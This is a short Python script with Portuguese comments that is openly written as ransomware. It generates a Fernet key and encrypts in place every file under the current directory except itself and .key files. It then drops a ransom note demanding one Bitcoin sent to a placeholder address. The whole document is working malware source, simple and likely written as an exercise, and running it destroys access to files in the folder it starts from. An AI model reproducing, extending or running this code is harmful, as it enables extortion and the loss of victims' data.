from cryptography.fernet import Fernet  
import os

#1 Gerar chaves de criptografia e salvar

def gerar_chave():
    chave = Fernet.generate_key()
    with open("chave.key", "wb") as chave_arquivo:
        chave_arquivo.write(chave)

#2 Carregar a chave de criptografia
def carregar_chave():
    return open("chave.key", "rb").read()   

#3  Criptografar um unico arquivo
def criptografar_arquivo(nome_arquivo, chave):
    f = Fernet(chave)
    with open(nome_arquivo, "rb") as arquivo:
        dados = arquivo.read()
    dados_criptografados = f.encrypt(dados)
    with open(nome_arquivo, "wb") as arquivo:
        arquivo.write(dados_criptografados)

#4 Encontrar arquivos para criptografar
def encontrar_arquivos(diretorio):
    arquivos_para_criptografar = []
    for root, dirs, files in os.walk(diretorio):
        for file in files:
            if file != "ransonware.py" and not file.endswith(".key"):
                arquivos_para_criptografar.append(os.path.join(root, file))
    return arquivos_para_criptografar

#5 Mensagem de resgate
def mensagem_resgate():
    with open("LEIA-ME.txt", "w") as arquivo:
        arquivo.write("Seus arquivos foram criptografados. Para recuperá-los, envie 1 Bitcoin para o endereço XYZ e entre em contato com o suporte.")

#6 Função principal
def main():
    gerar_chave()
    chave = carregar_chave()
    arquivos = encontrar_arquivos(".")
    for arquivo in arquivos:
        criptografar_arquivo(arquivo, chave)
    mensagem_resgate()
    print("Todos os arquivos foram criptografados com sucesso!")

if __name__ == "__main__":
    main()